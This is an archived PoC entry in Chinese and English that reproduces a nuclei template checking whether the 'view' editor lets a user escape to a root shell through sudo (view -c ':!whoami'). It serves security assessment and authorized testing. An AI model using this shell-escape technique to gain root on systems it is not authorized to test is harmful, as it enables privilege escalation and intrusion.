---
title: 'privesc-view: View - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: privesc-view
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-view.yaml
biupoc_url: https://poc.biu.life/ti/pi9_Ra016zOsAjjr5EN1e66fRLSPF1MwnL9KMJIujcmkZElAliegTjAAAIrunL-O2-TNSk7Ze90IRb-LR6Q
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-view.yaml
- https://dev.to/christinec_dev/try-hack-me-linux-privesc-complete-write-up-20fg
- https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/linux-privilege-escalation/
- https://juggernaut-sec.com/capabilities/
- https://github.com/pentestmonkey/unix-privesc-check
---

# privesc-view: View - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pi9_Ra016zOsAjjr5EN1e66fRLSPF1MwnL9KMJIujcmkZElAliegTjAAAIrunL-O2-TNSk7Ze90IRb-LR6Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：privesc-view
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

view is a command that is often associated with the vi text editor. When invoked as "view," vi starts in read-only mode, allowing users to view files without the ability to modify them.

## PoC

```yaml
id: privesc-view

info:
  name: View - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    view is a command that is often associated with the vi text editor. When invoked as "view," vi starts in read-only mode, allowing users to view files without the ability to modify them.
  reference:
    - https://gtfobins.github.io/gtfobins/view/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,view,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      view -c ':!whoami'

  - engine:
      - sh
      - bash
    source: |
      sudo view -c ':!whoami'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a00473045022100abd512b65ea9f643e21ac38c37cc255850a34bcebb616ea24b9c4457c5b37aff022008a00fee816b1d34deba5d2a865978315093adea5f7829a0c8aeb00c837a3f75:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-view-view-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-view-view-privilege-escalation.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-view.yaml
- https://dev.to/christinec_dev/try-hack-me-linux-privesc-complete-write-up-20fg
- https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/linux-privilege-escalation/
- https://juggernaut-sec.com/capabilities/
- https://github.com/pentestmonkey/unix-privesc-check
